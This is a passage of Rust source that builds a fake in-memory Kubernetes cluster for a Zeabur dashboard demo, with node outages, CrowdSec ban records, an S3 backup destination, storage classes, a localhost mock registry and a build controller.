        if pod.status.as_ref().and_then(|s| s.phase.as_deref()) == Some("Pending") {
            continue;
        }
        let Some(spec) = pod.spec.as_mut() else {
            continue;
        };
        let on_second = matches!(
            pod.metadata.name.as_deref(),
            Some(
                "web-7c9d8-fghij"
                    | "api-5f6b7-q8r1s"
                    | "redis-0"
                    | "dashboard-7d4c9-000x"
                    | "ingest-7d4c9-020x"
                    | "collector-7d4c9-010x"
                    | "enricher-7d4c9-030x"
            )
        );
        let node = if on_second {
            "vps-2"
        } else if i % 3 == 2 {
            "vps-3"
        } else {
            "vps-1"
        };
        spec.node_name = Some(node.to_owned());
        let app = pod
            .metadata
            .labels
            .as_ref()
            .and_then(|l| l.get("app"))
            .cloned()
            .unwrap_or_default();
        if let (Some((cpu, memory)), Some(container)) =
            (requests(&app), spec.containers.first_mut())
        {
            let limit = if app == "api" { "256Mi" } else { "1Gi" };
            container.resources = Some(from(
                json!({"requests": {"cpu": cpu, "memory": memory}, "limits": {"memory": limit}}),
            ));
        }
    }
}

/// One connection for every request.
struct Demo {
    cluster: Arc<dyn Cluster>,
    tools: bool,
}

impl ClusterAccess for Demo {
    fn for_request(&self, _parts: &Parts) -> Result<Arc<dyn Cluster>, Box<Problem>> {
        Ok(Arc::clone(&self.cluster))
    }

    fn handoff(&self, _parts: &Parts) -> Option<Handoff> {
        self.tools.then(|| Handoff {
            token: zeabur_kube::UserToken::new(SecretString::from("demo-token"))
                .expect("a valid token"),
            expires_at: Timestamp::now()
                .checked_add(SignedDuration::from_mins(30))
                .expect("in range"),
        })
    }
}

/// The `Ready` condition the kubelet keeps on every pod, from the containers' own.
fn ready_condition(pod: &mut Pod) {
    let created = pod.metadata.creation_timestamp.clone();
    let Some(status) = &mut pod.status else {
        return;
    };
    let conditions = status.conditions.get_or_insert_default();
    if conditions.iter().any(|c| c.type_ == "Ready") {
        return;
    }
    let containers = status.container_statuses.as_deref().unwrap_or_default();
    let ready = !containers.is_empty() && containers.iter().all(|c| c.ready);
    conditions.push(from(json!({
        "type": "Ready", "status": if ready { "True" } else { "False" }, "lastTransitionTime": created,
    })));
}

/// `ZEABUR_DEMO_DOWN`: the nodes and Deployments with these names are down, the nodes for 12
/// minutes.
fn down(s: &mut State, names: &str) {
    let down = |name: Option<&String>| name.is_some_and(|n| names.split(',').any(|d| d == n));
    let since = (clock() - SignedDuration::from_mins(12)).to_string();
    for node in &mut s.nodes {
        if down(node.metadata.name.as_ref()) {
            node.status.get_or_insert_with(Default::default).conditions = Some(vec![from(json!({
                "type": "Ready", "status": "Unknown", "reason": "NodeStatusUnknown",
                "message": "Kubelet stopped posting node status.", "lastTransitionTime": since,
            }))]);
        }
    }
    for objects in s.objects.values_mut() {
        for pod in &mut objects.pods {
            if !down(pod.spec.as_ref().and_then(|spec| spec.node_name.as_ref())) {
                continue;
            }
            // The node lifecycle controller marks the pods of a node that is silent.
            for condition in pod
                .status
                .iter_mut()
                .flat_map(|s| s.conditions.iter_mut().flatten())
            {
                if condition.type_ == "Ready" {
                    *condition = from(json!({
                        "type": "Ready", "status": "False", "reason": "NodeNotReady",
                        "lastTransitionTime": since,
                    }));
                }
            }
        }
        for deployment in &mut objects.deployments {
            if down(deployment.metadata.name.as_ref()) {
                deployment.status = Some(from(json!({"replicas": 1, "unavailableReplicas": 1})));
            }
        }
    }
}

/// The demo as an RKE2 cluster (`ZEABUR_DEMO_RKE2`).
fn rke2(s: &mut State) {
    let rke2 = |v: &str| v.replace("+k3s1", "+rke2r1").replace("-k3s1", "");
    s.version = rke2(&s.version);
    for (i, node) in s.nodes.iter_mut().enumerate() {
        let status = node.status.get_or_insert_with(Default::default);
        if let Some(info) = status.node_info.as_mut() {
            info.kubelet_version = rke2(&info.kubelet_version);
            info.container_runtime_version = rke2(&info.container_runtime_version);
        }
        status.addresses = Some(vec![from(
            json!({"type": "InternalIP", "address": format!("10.0.0.{}", i + 5)}),
        )]);
        node.spec.get_or_insert_with(Default::default).pod_cidrs =
            Some(vec![format!("10.42.{i}.0/24")]);
        let labels = node.metadata.labels.get_or_insert_with(Default::default);
        labels.insert(
            "installer.zeabur.com/provider".to_owned(),
            "hetzner".to_owned(),
        );
        labels.insert(
            "topology.kubernetes.io/region".to_owned(),
            "fsn1".to_owned(),
        );
        labels.insert(
            "topology.kubernetes.io/zone".to_owned(),
            "fsn1-dc14".to_owned(),
        );
    }
    let system = s
        .objects
        .entry("kube-system".to_owned())
        .or_insert_with(|| NamespaceObjects {
            namespace: "kube-system".to_owned(),
            ..NamespaceObjects::default()
        });
    // RKE2 runs the control plane as static pods; kube-apiserver shows each as a mirror pod.
    for component in ["etcd", "kube-apiserver"] {
        system.pods.push(from(json!({
            "metadata": {"name": format!("{component}-vps-1"), "namespace": "kube-system",
                "uid": format!("kube-system-{component}-vps-1"),
                "labels": {"component": component, "tier": "control-plane"},
                "annotations": {"kubernetes.io/config.mirror": "2b6f0c1d9e8a7f65",
                                "kubernetes.io/config.source": "file"},
                "ownerReferences": [{"apiVersion": "v1", "kind": "Node", "name": "vps-1",
                    "uid": "node-vps-1", "controller": true}]},
            "spec": {"nodeName": "vps-1", "containers": [{"name": component, "image": "example",
                "resources": {"requests": {"cpu": "200m", "memory": "512Mi"}}}]},
            "status": {"phase": "Running", "containerStatuses": [{"name": component,
                "ready": true, "restartCount": 0, "image": "example", "imageID": "",
                "state": {"running": {}}}]}
        })));
    }
}

/// CrowdSec beside Traefik, with what its `cscli` answers: seven addresses blocked, five of them
/// after attacks on the shop and its API, and an attack on the shop that it only recorded.
fn crowdsec(s: &mut State) {
    let namespace = "crowdsec";
    s.dynamic.push(component_workload(
        namespace,
        "crowdsec-lapi",
        &json!({"k8s-app": "crowdsec", "type": "lapi", "helm.sh/chart": "crowdsec-0.24.3"}),
    ));
    s.dynamic.push(from(json!({
        "apiVersion": "traefik.io/v1alpha1", "kind": "Middleware",
        "metadata": {"name": "bouncer", "namespace": namespace},
        "spec": {"plugin": {"crowdsec-bouncer": {"enabled": true}}}
    })));
    let pod = |namespace: &str, name: &str, labels: Value| -> Pod {
        from(json!({
            "metadata": {"name": name, "namespace": namespace, "labels": labels},
            "spec": {"nodeName": "vps-1", "containers": [{"name": "main", "image": "example"}]},
            "status": {"phase": "Running", "containerStatuses": [{"name": "main", "ready": true,
                "restartCount": 0, "image": "example", "imageID": "", "state": {"running": {}}}]}
        }))
    };
    let part = |part: &str| json!({"k8s-app": "crowdsec", "type": part});
    let objects = |namespace: &str, pods: Vec<Pod>| NamespaceObjects {
        namespace: namespace.to_owned(),
        pods,
        ..NamespaceObjects::default()
    };
    s.objects.insert(
        namespace.to_owned(),
        objects(
            namespace,
            vec![
                pod(namespace, "crowdsec-lapi-0", part("lapi")),
                pod(namespace, "crowdsec-agent-0", part("agent")),
            ],
        ),
    );
    // The agent reads the log of the Traefik on its node.
    let traefik = s
        .objects
        .get_mut("kube-system")
        .into_iter()
        .flat_map(|objects| &mut objects.pods)
        .filter(|pod| {
            let name = pod.metadata.name.as_deref();
            name.is_some_and(|name| name.starts_with("traefik-"))
        });
    for spec in traefik.filter_map(|pod| pod.spec.as_mut()) {
        spec.node_name.get_or_insert_with(|| "vps-1".to_owned());
    }
    // The API compares these with its own clock.
    let now = Timestamp::now();
    let alerts: Vec<Value> = [
        (
            "203.0.113.24",
            "NL",
            "crowdsecurity/http-probing",
            "3h48m0s",
            12,
        ),
        (
            "198.51.100.7",
            "US",
            "crowdsecurity/http-bf-wordpress_bf",
            "3h21m0s",
            39,
        ),
        (
            "203.0.113.180",
            "BR",
            "crowdsecurity/http-cve-2021-41773",
            "2h55m0s",
            65,
        ),
        (
            "2001:db8:4f::19",
            "DE",
            "crowdsecurity/http-sensitive-files",
            "2h10m0s",
            110,
        ),
        (
            "198.51.100.91",
            "FR",
            "crowdsecurity/http-bad-user-agent",
            "1h34m0s",
            146,
        ),
        (
            "192.0.2.66",
            "VN",
            "crowdsecurity/http-path-traversal-probing",
            "52m0s",
            188,
        ),
        (
            "192.0.2.140",
            "SG",
            "crowdsecurity/http-crawl-non_statics",
            "11m0s",
            229,
        ),
    ]
    .into_iter()
    .map(|(address, country, scenario, left, minutes)| {
        json!({
            "scenario": scenario, "source": {"scope": "Ip", "value": address, "cn": country},
            "created_at": (now - SignedDuration::from_mins(minutes)).to_string(),
            "decisions": [{"duration": left, "scenario": scenario, "scope": "Ip",
                "value": address, "type": "ban", "simulated": false}]
        })
    })
    .collect();
    let on = |mut alert: Value, host: &str| {
        let events = json!([{"meta": [{"key": "target_fqdn", "value": host}]}]);
        if let Some(fields) = alert.as_object_mut() {
            fields.insert("events".to_owned(), events);
        }
        alert
    };
    let targets = [
        "shop.example.com",
        "shop.example.com",
        "api.shop.example.com",
        "shop.example.com",
        "api.shop.example.com",
    ];
    let mut attacks: Vec<Value> = alerts
        .iter()
        .zip(targets)
        .map(|(alert, host)| on(alert.clone(), host))
        .collect();
    attacks.push(on(
        json!({
            "scenario": "crowdsecurity/http-crawl-non_statics",
            "source": {"scope": "Ip", "value": "198.51.100.42", "cn": "JP"},
            "created_at": (now - SignedDuration::from_hours(30)).to_string(), "decisions": null
        }),
        "shop.example.com",
    ));
    let lapi = "crowdsec/crowdsec-lapi-0";
    let agent = "crowdsec/crowdsec-agent-0 cscli metrics show acquisition -o json";
    let answers = [
        (lapi.to_owned(), json!([])),
        (
            format!("{lapi} cscli decisions list --limit 100 -o json"),
            json!(alerts),
        ),
        (
            format!("{lapi} cscli alerts list --limit 20 -o json"),
            json!(alerts),
        ),
        (
            format!("{lapi} timeout -s KILL 20 cscli alerts list --since 7d --limit 100 -o json"),
            json!(attacks),
        ),
        (
            format!("{lapi} cscli bouncers list -o json"),
            json!([{"name": "traefik", "type": "Crowdsec-Bouncer-Traefik-Plugin", "revoked": false, "last_pull": now.to_string()}]),
        ),
        (
            agent.to_owned(),
            json!({"acquisition": {"file:/var/log/containers/traefik.log": {"reads": 48_213, "parsed": 48_213}}}),
        ),
    ];
    s.stream_output.extend(
        answers
            .into_iter()
            .map(|(command, answer)| (command, answer.to_string().into_bytes())),
    );
}

/// One S3 destination on the cluster's list, `r2-backups`, whose keys shop's Redis volume backups
/// copied.
fn s3_destinations(s: &mut State) {
    let namespace = "zeabur-s3-destinations";
    let labels = json!({"zeabur.com/s3-destination": "r2-backups"});
    s.namespaces
        .push(from(json!({"metadata": {"name": namespace}})));
    s.objects.insert(
        namespace.to_owned(),
        NamespaceObjects {
            namespace: namespace.to_owned(),
            config_maps: vec![from(json!({
                "metadata": {"name": "r2-backups", "namespace": namespace, "labels": labels,
                             "resourceVersion": "1"},
                "data": {"endpoint": "https://4f1c.r2.cloudflarestorage.com",
                         "bucket": "acme-backups", "region": "auto", "prefix": "zeabur"}
            }))],
            secrets: vec![SecretSummary {
                secret: from(json!({
                    "metadata": {"name": "r2-backups", "namespace": namespace, "labels": labels,
                                 "resourceVersion": "1"},
                    "type": "Opaque"
                })),
                key_count: 2,
            }],
            ..NamespaceObjects::default()
        },
    );
    if let Some(shop) = s.objects.get_mut("shop") {
        shop.secrets.push(SecretSummary {
            secret: from(json!({
                "metadata": {"name": "data-redis-0-backup", "namespace": "shop", "labels": labels,
                             "annotations": {
                                 "zeabur.com/s3-destination-keys":
                                     "AWS_ACCESS_KEY_ID,AWS_SECRET_ACCESS_KEY"},
                             "resourceVersion": "22"},
                "type": "Opaque"
            })),
            key_count: 3,
        });
    }
    if let Some(lab) = s.objects.get_mut("lab") {
        lab.secrets.push(SecretSummary {
            secret: from(json!({
                "metadata": {"name": "pg-backups-s3", "namespace": "lab", "labels": labels,
                             "annotations": {
                                 "zeabur.com/s3-destination-keys":
                                     "ACCESS_KEY_ID,SECRET_ACCESS_KEY"},
                             "resourceVersion": "23"},
                "type": "Opaque"
            })),
            key_count: 3,
        });
    }
    s.secret_values.insert(
        format!("{namespace}/r2-backups"),
        [
            ("AWS_ACCESS_KEY_ID", "demo-access-key"),
            ("AWS_SECRET_ACCESS_KEY", "demo-secret-key"),
        ]
        .into_iter()
        .map(|(k, v)| (k.to_owned(), v.as_bytes().to_vec()))
        .collect(),
    );
}

/// What the node list counts per node: Deployment pods owned by their ReplicaSets, a DaemonSet's
/// pod on each node, Zeabur's own pod and a pod without a controller on `vps-3`, a `worker` with
/// scratch space, and the `db` whose volume local-path keeps on `vps-3`.
fn maintenance(s: &mut State) {
    for objects in s.objects.values_mut() {
        let deployments: Vec<(String, BTreeMap<String, String>)> = objects
            .deployments
            .iter()
            .filter_map(|d| {
                Some((
                    d.metadata.name.clone()?,
                    d.spec.as_ref()?.selector.match_labels.clone()?,
                ))
            })
            .collect();
        for pod in &mut objects.pods {
            let name = pod.metadata.name.clone().unwrap_or_default();
            if !zeabur_graph::OwnerGraph::references(&pod.metadata).is_empty() {
                continue;
            }
            let labels = pod.metadata.labels.get_or_insert_with(Default::default);
            let owner = deployments
                .iter()
                .find(|(_, selector)| selector.iter().all(|(k, v)| labels.get(k) == Some(v)))
                .map(|(deployment, _)| deployment.clone());
            let Some(deployment) = owner else {
                continue;
            };
            let hash = name
                .strip_prefix(&format!("{deployment}-"))
                .and_then(|rest| rest.split('-').next())
                .filter(|hash| !hash.is_empty())
                .unwrap_or("5d8f7c9b6")
                .to_owned();
            labels.insert("pod-template-hash".to_owned(), hash.clone());
            pod.metadata.owner_references = Some(vec![from(json!({
                "apiVersion": "apps/v1", "kind": "ReplicaSet", "name": format!("{deployment}-{hash}"),
                "uid": "00000000-0000-0000-0000-000000000000", "controller": true}))]);
        }
        for pod in &mut objects.pods {
            let app = pod
                .metadata
                .labels
                .as_ref()
                .and_then(|l| l.get("app"))
                .cloned()
                .unwrap_or_default();
            let volume: Option<Value> = match app.as_str() {
                "worker" => Some(json!({"name": "scratch", "emptyDir": {}})),
                "db" if objects.namespace == "shop" => Some(
                    json!({"name": "data", "persistentVolumeClaim": {"claimName": "data-db-0"}}),
                ),
                _ => None,
            };
            if let (Some(volume), Some(spec)) = (volume, pod.spec.as_mut()) {
                if app == "db" {
                    spec.node_name = Some("vps-3".to_owned());
                }
                spec.volumes.get_or_insert_with(Vec::new).push(from(volume));
            }
        }
    }
    if let Some(shop) = s.objects.get_mut("shop") {
        for claim in &mut shop.persistent_volume_claims {
            if claim.metadata.name.as_deref() == Some("data-db-0") {
                claim.spec.get_or_insert_with(Default::default).volume_name =
                    Some("pvc-8e2d41c7-5b0a-4f3e-9c61-2a7d0e9b4f18".to_owned());
            }
        }
        if let Some(web) = shop.pods.iter_mut().find(|p| {
            p.metadata
                .labels
                .as_ref()
                .and_then(|l| l.get("app"))
                .map(String::as_str)
                == Some("web")
        }) {
            web.spec.get_or_insert_with(Default::default).node_name = Some("vps-3".to_owned());
        }
    }
    s.served.extend([
        ServedResource::readable("", "v1", "persistentvolumes", "PersistentVolume", false),
        ServedResource::readable(
            "policy",
            "v1",
            "poddisruptionbudgets",
            "PodDisruptionBudget",
            true,
        ),
    ]);
    // Keeps both of shop's web replicas running, so moving replicas off vps-3 waits.
    s.dynamic.push(from(json!({
        "apiVersion": "policy/v1", "kind": "PodDisruptionBudget",
        "metadata": {"name": "web", "namespace": "shop"},
        "spec": {"minAvailable": 2, "selector": {"matchLabels": {"app": "web"}}},
        "status": {"disruptionsAllowed": 0, "currentHealthy": 2, "desiredHealthy": 2,
            "expectedPods": 2, "observedGeneration": 1}
    })));
    s.dynamic.push(from(json!({
        "apiVersion": "v1", "kind": "PersistentVolume",
        "metadata": {"name": "pvc-8e2d41c7-5b0a-4f3e-9c61-2a7d0e9b4f18"},
        "spec": {"capacity": {"storage": "20Gi"}, "accessModes": ["ReadWriteOnce"],
            "storageClassName": "local-path",
            "claimRef": {"namespace": "shop", "name": "data-db-0"},
            "hostPath": {"path": "/var/lib/rancher/k3s/storage/pvc-8e2d41c7_shop_data-db-0"},
            "nodeAffinity": {"required": {"nodeSelectorTerms": [{"matchExpressions": [
                {"key": "kubernetes.io/hostname", "operator": "In", "values": ["vps-3"]}]}]}}},
        "status": {"phase": "Bound"}
    })));
    let nodes: Vec<String> = s
        .nodes
        .iter()
        .filter_map(|n| n.metadata.name.clone())
        .collect();
    let system = s
        .objects
        .entry("kube-system".to_owned())
        .or_insert_with(|| NamespaceObjects {
            namespace: "kube-system".to_owned(),
            ..NamespaceObjects::default()
        });
    for (i, node) in nodes.iter().enumerate() {
        system.pods.push(from(json!({
            "metadata": {"name": format!("svclb-traefik-4e1f2a9c-{}", ["x7k2p", "m3q8d", "t9w4z"].get(i).copied().unwrap_or("r5n1v")),
                "namespace": "kube-system", "labels": {"app": "svclb-traefik-4e1f2a9c"},
                "ownerReferences": [{"apiVersion": "apps/v1", "kind": "DaemonSet",
                    "name": "svclb-traefik-4e1f2a9c", "uid": "00000000-0000-0000-0000-000000000000",
                    "controller": true}]},
            "spec": {"nodeName": node, "containers": [{"name": "lb-tcp-80", "image": "example"}]},
            "status": {"phase": "Running", "containerStatuses": [{"name": "lb-tcp-80",
                "ready": true, "restartCount": 0, "image": "example", "imageID": "",
                "state": {"running": {}}}]}
        })));
    }
    s.dynamic.push(from(json!({
        "apiVersion":"metrics.k8s.io/v1beta1", "kind":"PodMetrics",
        "metadata":{"namespace":"kube-system","name":"svclb-traefik-4e1f2a9c-m3q8d"},
        "containers":[{"name":"lb-tcp-80","usage":{"cpu":"80m","memory":"170Mi"}}]
    })));
    s.namespaces
        .push(from(json!({"metadata": {"name": "zeabur"}})));
    s.objects.insert(
        "zeabur".to_owned(),
        NamespaceObjects {
            namespace: "zeabur".to_owned(),
            pods: vec![from(json!({
                "metadata": {"name": "zeabur-6c9f7d8b5-r2xkq", "namespace": "zeabur",
                    "labels": {"app.kubernetes.io/name": "zeabur", "pod-template-hash": "6c9f7d8b5"},
                    "ownerReferences": [{"apiVersion": "apps/v1", "kind": "ReplicaSet",
                        "name": "zeabur-6c9f7d8b5", "uid": "00000000-0000-0000-0000-000000000000",
                        "controller": true}]},
                "spec": {"nodeName": "vps-3", "containers": [{"name": "zeabur", "image": "example",
                    "resources": {"requests": {"cpu": "100m", "memory": "256Mi"}}}]},
                "status": {"phase": "Running", "containerStatuses": [{"name": "zeabur",
                    "ready": true, "restartCount": 0, "image": "example", "imageID": "",
                    "state": {"running": {}}}]}
            }))],
            ..NamespaceObjects::default()
        },
    );
    s.dynamic.push(from(json!({
        "apiVersion": "metrics.k8s.io/v1beta1", "kind": "PodMetrics",
        "metadata": {"name": "zeabur-6c9f7d8b5-r2xkq", "namespace": "zeabur"},
        "timestamp": minutes_ago(0), "window": "15.012s",
        "containers": [{"name": "zeabur", "usage": {"cpu": "14m", "memory": "41Mi"}}]
    })));
    if let Some(lab) = s.objects.get_mut("lab") {
        lab.pods.push(from(json!({
            "metadata": {"name": "debug-toolbox", "namespace": "lab",
                "labels": {"run": "debug-toolbox"}},
            "spec": {"nodeName": "vps-3", "containers": [{"name": "debug-toolbox",
                "image": "example"}]},
            "status": {"phase": "Running", "containerStatuses": [{"name": "debug-toolbox",
                "ready": true, "restartCount": 0, "image": "example", "imageID": "",
                "state": {"running": {}}}]}
        })));
    }
}

/// k3s's local-path as the default class and Longhorn's two classes beside it. Every claim gets a
/// PersistentVolume; a local-path one is pinned to the node of the pod that mounts it.
fn storage(s: &mut State) {
    let class = |name: &str, provisioner: &str, expands: bool, default: bool, binding: &str| {
        from::<StorageClass>(json!({"metadata": {"name": name, "annotations": {
                "storageclass.kubernetes.io/is-default-class": default.to_string()}},
            "provisioner": provisioner, "allowVolumeExpansion": expands,
            "reclaimPolicy": "Delete", "volumeBindingMode": binding}))
    };
    let refused = s
        .forbidden_resources
        .contains("storageclasses.storage.k8s.io");
    s.storage_classes = (!refused).then(|| {
        vec![
            class(
                "local-path",
                "rancher.io/local-path",
                false,
                true,
                "WaitForFirstConsumer",
            ),
            from::<StorageClass>(json!({"metadata": {"name": "longhorn"},
                "provisioner": "driver.longhorn.io", "allowVolumeExpansion": true,
                "reclaimPolicy": "Delete", "volumeBindingMode": "Immediate",
                "parameters": {"numberOfReplicas": "2"}})),
            from::<StorageClass>(json!({"metadata": {"name": "longhorn-local"},
                "provisioner": "driver.longhorn.io", "allowVolumeExpansion": true,
                "reclaimPolicy": "Delete", "volumeBindingMode": "Immediate",
                "parameters": {"numberOfReplicas": "1", "dataLocality": "strict-local"}})),
        ]
    });
    // The metrics store's disk: a component's, so no project's.
    s.objects.insert(
        "observability".to_owned(),
        NamespaceObjects {
            namespace: "observability".to_owned(),
            persistent_volume_claims: vec![from(json!({
                "metadata": {"name": METRICS_CLAIM, "namespace": "observability"},
                "spec": {"accessModes": ["ReadWriteOnce"], "storageClassName": "longhorn",
                    "resources": {"requests": {"storage": "20Gi"}}},
                "status": {"phase": "Bound", "capacity": {"storage": "20Gi"}}
            }))],
            ..NamespaceObjects::default()
        },
    );
    let first = s
        .nodes
        .first()
        .and_then(|n| n.metadata.name.clone())
        .unwrap_or_default();
    let mut volumes = Vec::new();
    for (namespace, objects) in &mut s.objects {
        let node_of = |claim: &str| {
            objects
                .pods
                .iter()
                .find(|pod| {
                    let name = pod.metadata.name.as_deref().unwrap_or_default();
                    claim == name
                        || claim == format!("data-{name}")
                        || pod
                            .spec
                            .iter()
                            .flat_map(|s| s.volumes.iter().flatten())
                            .any(|v| {
                                v.persistent_volume_claim
                                    .as_ref()
                                    .is_some_and(|c| c.claim_name == claim)
                            })
                })
                .and_then(|pod| pod.spec.as_ref()?.node_name.clone())
                .unwrap_or_else(|| first.clone())
        };
        let nodes: Vec<String> = objects
            .persistent_volume_claims
            .iter()
            .map(|c| node_of(c.metadata.name.as_deref().unwrap_or_default()))
            .collect();
        for (claim, node) in objects.persistent_volume_claims.iter_mut().zip(nodes) {
            let name = claim.metadata.name.clone().unwrap_or_default();
            let class = if (namespace == "shop" && name == "data-redis-0") || name == METRICS_CLAIM
            {
                "longhorn"
            } else {
                "local-path"
            };
            let spec = claim.spec.get_or_insert_with(Default::default);
            spec.storage_class_name
                .get_or_insert_with(|| class.to_owned());
            if spec.volume_name.is_some() {
                continue;
            }
            let volume = format!("pvc-{:016x}", hash(&format!("{namespace}/{name}")));
            spec.volume_name = Some(volume.clone());
            let size = spec
                .resources
                .as_ref()
                .and_then(|r| r.requests.as_ref())
                .and_then(|r| r.get("storage"))
                .map_or_else(String::new, |q| q.0.clone());
            let source = if class == "local-path" {
                json!({"hostPath": {"path": format!("/var/lib/rancher/k3s/storage/{volume}_{namespace}_{name}")},
                    "nodeAffinity": {"required": {"nodeSelectorTerms": [{"matchExpressions": [
                        {"key": "kubernetes.io/hostname", "operator": "In", "values": [node]}]}]}}})
            } else {
                volumes.extend(longhorn_volume(&volume));
                json!({"csi": {"driver": "driver.longhorn.io", "volumeHandle": volume}})
            };
            let mut spec = json!({"capacity": {"storage": size}, "accessModes": ["ReadWriteOnce"],
                "storageClassName": class, "persistentVolumeReclaimPolicy": "Delete",
                "claimRef": {"namespace": namespace, "name": name}});
            if let (Some(spec), Some(source)) = (spec.as_object_mut(), source.as_object()) {
                spec.extend(source.clone());
            }
            volumes.push(from(json!({"apiVersion": "v1", "kind": "PersistentVolume",
                "metadata": {"name": volume}, "spec": spec, "status": {"phase": "Bound"}})));
        }
    }
    s.dynamic.extend(volumes);
}

/// Longhorn's objects for a volume with a healthy copy on each of two nodes.
fn longhorn_volume(name: &str) -> Vec<DynamicObject> {
    let volume = json!({"apiVersion": "longhorn.io/v1beta2", "kind": "Volume",
        "metadata": {"name": name, "namespace": "longhorn-system"},
        "spec": {"numberOfReplicas": 2},
        "status": {"state": "attached", "robustness": "healthy"}});
    let replica = |node: &str| {
        json!({"apiVersion": "longhorn.io/v1beta2", "kind": "Replica",
            "metadata": {"name": format!("{name}-{node}"), "namespace": "longhorn-system",
                "labels": {"longhornvolume": name}},
            "spec": {"active": true, "healthyAt": "2026-10-01T00:00:00Z", "nodeID": node}})
    };
    [volume, replica("vps-2"), replica("vps-3")]
        .into_iter()
        .map(from)
        .collect()
}

/// The digest under each tag that [`fake_registry`] took.
type Pushed = Arc<std::sync::Mutex<BTreeMap<String, String>>>;

/// A registry that takes a folder pushed as an OCI artifact and keeps only its digest.
async fn fake_registry(pushed: Pushed) -> std::io::Result<String> {
    use axum::body::Body;
    use axum::extract::Request;
    use axum::http::{StatusCode, header};
    use axum::response::{IntoResponse as _, Response};

    let router = axum::Router::new().fallback(async move |request: Request| {
        let (parts, body) = request.into_parts();
        let bytes = axum::body::to_bytes(body, usize::MAX)
            .await
            .unwrap_or_default();
        let digest = format!("sha256:{}", hex::encode(Sha256::digest(&bytes)));
        let path = parts.uri.path();
        if let Some((_, tag)) = path.split_once("/manifests/")
            && let Ok(mut pushed) = pushed.lock()
        {
            pushed.insert(tag.to_owned(), digest.clone());
        }
        match parts.method.as_str() {
            "POST" | "PATCH" => Response::builder()
                .status(StatusCode::ACCEPTED)
                .header(
                    header::LOCATION,
                    format!(
                        "{}/session",
                        path.trim_end_matches("/session").trim_end_matches('/')
                    ),
                )
                .body(Body::empty())
                .unwrap_or_default(),
            "PUT" => Response::builder()
                .status(StatusCode::CREATED)
                .header("docker-content-digest", digest)
                .body(Body::empty())
                .unwrap_or_default(),
            _ => StatusCode::NOT_FOUND.into_response(),
        }
    });
    let listener = tokio::net::TcpListener::bind("127.0.0.1:0").await?;
    let address = listener.local_addr()?.to_string();
    tokio::spawn(async move { axum::serve(listener, router).await });
    Ok(address)
}

/// The build registry, which [`fake_registry`] plays.
const REGISTRY: &str = "zot.zot.svc:5000";

/// Zeabur Builder's controller: starts the `BuildRun`s that people make. One of an uploaded folder
/// waits until the registry has the folder.
fn build_controller(cluster: MemoryCluster, pushed: Pushed) {
    controller(cluster, 400, move |s| start_builds(s, &pushed));
}

/// Runs `pass` before it returns, so that the first page already shows what it does, then every
/// `millis` milliseconds.
fn controller(cluster: MemoryCluster, millis: u64, pass: impl Fn(&mut State) + Send + 'static) {
    cluster.update(&pass);
    tokio::spawn(async move {
        loop {
            tokio::time::sleep(std::time::Duration::from_millis(millis)).await;
            cluster.update(&pass);
        }
    });
}

/// Sets `status.<key>` of an object.
fn set_status(object: &mut DynamicObject, key: &str, value: Value) {
    if let Some(status) = object
        .data
        .as_object_mut()
        .map(|data| data.entry("status").or_insert_with(|| json!({})))
        .and_then(Value::as_object_mut)
    {
        status.insert(key.to_owned(), value);
    }
}

/// The digest's first `len` hexadecimal digits, after `sha256:`.
fn short_digest(digest: &str, len: usize) -> &str {
    digest.get(7..7 + len).unwrap_or_default()
}

/// The object as a `K`, when it is one.
fn parsed<K>(object: &DynamicObject) -> Option<K>
where
    K: kube::Resource<DynamicType = ()> + serde::de::DeserializeOwned,
{
    let types = object.types.as_ref()?;
    (types.kind == K::kind(&()) && types.api_version == K::api_version(&()))
        .then(|| zeabur_modules::try_parsed(object).expect("a valid object of its kind"))
}

fn start_builds(s: &mut State, pushed: &Pushed) {
    let now = Timestamp::now();
    let archives: BTreeSet<_> = s
        .dynamic
        .iter()
        .filter_map(parsed::<Build>)
        .filter(|b| matches!(b.spec.source.kind, SourceKind::Archive))
        .map(|b| (b.metadata.namespace, b.metadata.name))
        .collect();
    for object in &mut s.dynamic {
        let Some(mut run) = parsed::<BuildRun>(object) else {
            continue;
        };
        let name = run.metadata.name.clone().unwrap_or_default();
        let namespace = run.metadata.namespace.clone().unwrap_or_default();
        let build = run.spec.build_ref.clone();
        let waits = run.spec.revision.is_none()
            && archives.contains(&(Some(namespace.clone()), Some(build.clone())));
        let status = run.status.get_or_insert_default();
        let new = status.phase.is_none();
        let still_waits = waits && status.phase == Some(Phase::Pending);
        if !(new || still_waits) {
            continue;
        }
        if waits && new {
            status.phase = Some(Phase::Pending);
            status.reason = Some(Reason::WaitingForUpload);
            status.upload = Some(Upload {
                image: format!("{REGISTRY}/{namespace}/{build}/source:{name}"),
                secret_name: format!("{name}-upload"),
                expiration_time: now
                    .checked_add(SignedDuration::from_mins(15))
                    .unwrap_or(now),
            });
            s.secret_values.insert(
                format!("{namespace}/{name}-upload"),
                BTreeMap::from([("token".to_owned(), b"demo-token".to_vec())]),
            );
        } else {
            if waits {
                let Some(revision) = pushed.lock().ok().and_then(|p| p.get(&name).cloned()) else {
                    continue;
                };
                status.source = Some(RunSource {
                    revision,
                    git_ref: None,
                });
                status.upload = None;
                status.reason = None;
            }
            status.phase = Some(Phase::Building);
            status.start_time = Some(now);
        }
        *object = from_typed(run);
    }
    finish_builds(s, now);
}

/// A run of an uploaded folder that has been building for eight seconds succeeds, and its `Build`
/// has an image. Runs of a Git commit keep building.
fn finish_builds(s: &mut State, now: Timestamp) {
    let mut finished = Vec::new();
    for object in &mut s.dynamic {
        let Some(mut run) = parsed::<BuildRun>(object) else {
            continue;
        };
        let digest = run
            .revision()
            .filter(|r| r.starts_with("sha256:"))
            .map(str::to_owned);
        let (Some(digest), Some(status)) = (digest, run.status.as_mut()) else {
            continue;
        };
        let Some(started) = status.start_time.filter(|t| {
            status.phase == Some(Phase::Building)
                && now.duration_since(*t) >= SignedDuration::from_secs(8)
        }) else {
            continue;
        };
        status.phase = Some(Phase::Succeeded);
        // A run from the fixtures started days ago and took a few minutes.
        status.completion_time = started
            .checked_add(SignedDuration::from_secs(215))
            .ok()
            .map(|t| t.min(now));
        status.image_digest = Some(digest.clone());
        *object = from_typed(&run);
        finished.push((run, digest));
    }
    for (run, digest) in finished {
        for object in &mut s.dynamic {
            let Some(mut build) = parsed::<Build>(object).filter(|b| {
                b.metadata.namespace == run.metadata.namespace
                    && b.metadata.name.as_ref() == Some(&run.spec.build_ref)
            }) else {
                continue;
            };
            let output = build.spec.output.as_ref().and_then(|o| o.image.as_deref());
            let image = format!(
                "{}:{}@{digest}",
                output.unwrap_or_default(),
                short_digest(&digest, 7)
